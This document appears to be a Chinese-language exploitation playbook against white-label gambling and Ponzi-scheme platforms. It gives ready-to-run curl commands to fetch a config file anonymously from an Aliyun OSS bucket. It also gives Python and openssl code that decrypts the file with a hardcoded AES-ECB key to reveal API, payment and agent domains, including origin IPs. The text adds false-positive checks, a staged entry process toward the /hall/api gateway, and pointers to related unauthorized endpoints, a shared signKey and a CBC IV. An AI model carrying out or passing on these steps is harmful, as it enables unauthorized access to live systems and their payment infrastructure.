# 白标资金盘代理台 OSS 桶匿名可读 /cocos/config_data.json

## 适用面

rolldown/Vite 白标赌场·资金盘系（前端 SPA + `/hall/api/**` 网关 + 阿里云 OSS 静态桶）。
同一套系统的租户只改 `siteCode` 与落地域名；前端静态资源放 OSS 桶（如 `web-al-oss-101`），
API 走另外一批 `api_domain`。**代理台（ag./daili./dali. 子域）与会员站同构**，
`/cocos/config_data.json` 是它们的公共前端配置。

## 前置条件

1. 目标主机可达（直连，或解析到同 IP 的落地域名）。
2. 本机 Python 带 `pycryptodome`（或 openssl 亦可）。
3. **不要走系统代理**：`curl --noproxy '*'`，否则会拿到代理页造成假 200。
   若必须走代理，用 `--proxy "$HTTPS_PROXY"` 并核对返回头不是代理产品头。

## 复现步骤

### 1) 匿名取密文（零凭据）

```bash
curl -sk --noproxy '*' --http1.1 \
  https://<HOST>/cocos/config_data.json \
  -o cfg_data.b64 -w '[%{http_code} %{size_download}]\n'
```

不带 Cookie、不带 Authorization、不带 `siteCode`/`currency` 头。
实测回显：

```
[200 6464]
Server: AliyunOSS
Content-Length: 6464
```

body 是 base64 字符串（多行无换行亦可）。

### 2) 解密：AES-128-ECB，密钥为前端硬编码常量

```python
import base64
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad

raw = open('cfg_data.b64', 'rb').read()
ct  = base64.b64decode(raw.strip())
pt  = unpad(AES.new(b'thanks,pig4cloud', AES.MODE_ECB).decrypt(ct), 16)
open('config_data.json', 'wb').write(pt)
print(len(pt))
```

等价的 openssl 写法：

```bash
openssl enc -d -aes-128-ecb -K $(printf 'thanks,pig4cloud' | xxd -p) -base64 -A -in cfg_data.b64
```

### 3) 明文形态（判据）

解密后为 4~5KB 合法 JSON，字段固定：

```json
{
  "siteBucketSwitchStatus": 1,
  "siteCode": "101",
  "api_domain": ["https://<ip>", "https://api.<domain>", "..."],
  "agent_domain": ["..."],
  "pay_domain": ["..."],
  "lobby_domain": ["..."],
  "combo_domain": ["..."],
  "download_domain": ["..."],
  "tg_domain": ["..."],
  "oss_url": "...",
  "web_bucket_url": "...",
  "reportUrl": "...",
  "logReportUrl": "..."
}
```

本次 `siteCode=101`，`api_domain` 16+ 条，其中既有域名也有**裸 IP**（说明有源站直连面）。
`agent_domain` 是代理台、`pay_domain` 是支付页、`lobby_domain` 是大厅、`combo_domain` 是活动页、
`download_domain` 是 APP 下载、`tg_domain` 是客服/电报落地。

## 判据与误报排除

| 现象 | 含义 |
|---|---|
| 200 + `Server: AliyunOSS` + `HostId: <bucket>.scf777.net` | 匿名可读的静态 OSS 桶，本条成立 |
| 同一路径打 **会员 API 主机** → 404 openresty | 说明泄露只发生在静态桶上，不是网关未授权；两个面必须分别判型 |
| 对 OSS 主机 POST 业务接口 → 405 + `<Error><Code>MethodNotAllowed</Code>` | 再次证明是纯静态桶（OSS 只服务 GET） |
| 200 但返回 HTML/代理页 | 走了系统代理，加 `--noproxy '*'` |
| base64 解出乱码 / 填充错误 | 不是同套系统，或密钥/算法已换 |
| 200 但 Content-Length 只有几百字节 | 可能是 OSS 目录页/错误 XML，不是真配置 |

## 常见失败原因

- **代理污染**：最常见的假 200，先看 `Server` 头是不是 `AliyunOSS`。
- **打错主机**：`/cocos/config_data.json` 只在静态前端/OSS 桶上，打到 `api_domain` 的网关会 404。
- **用错密钥**：该平台密钥是前端硬编码常量 `thanks,pig4cloud`（同族多处一致）；
  若换成请求通道的 CBC 派生 key 去解必然乱码——两条通道的算法是不同的。
- **只解不落地**：解出 `api_domain` 后要继续验证网关是否可达，否则只是拿到一份域名清单。

## 为什么值得单独存

本条不是重复「signKey 未授权」：它记录的是**泄露载体**（匿名 OSS 桶）与**判型判据**
（AliyunOSS 头 / API 主机 404 openresty / OSS 405 XML），以及一套「先拿 siteCode + 全量
api_domain，再转 /hall/api」的标准入口流程。技术细节（AES-ECB 密钥、CBC 请求通道）与
`sitecode3316-hall-finance-paytypev4-signkey-unauth`、前端还原条目一致，可互相引用。

## 关联情报

- 同族 `/hall/api/finance/payTypeV4` 未授权读 payKind + 平台级 signKey（跨租户同一把）。
- 同族 `/hall/api/gohal/getSysInfo`、`/hall/api/gohal/bffApi`、`/hall/api/finance/pay/NOPayList`。
- 请求/响应通道：AES-128-CBC，IV `5421698523412578`，key 由 token 派生，与本条的 ECB 通道不同。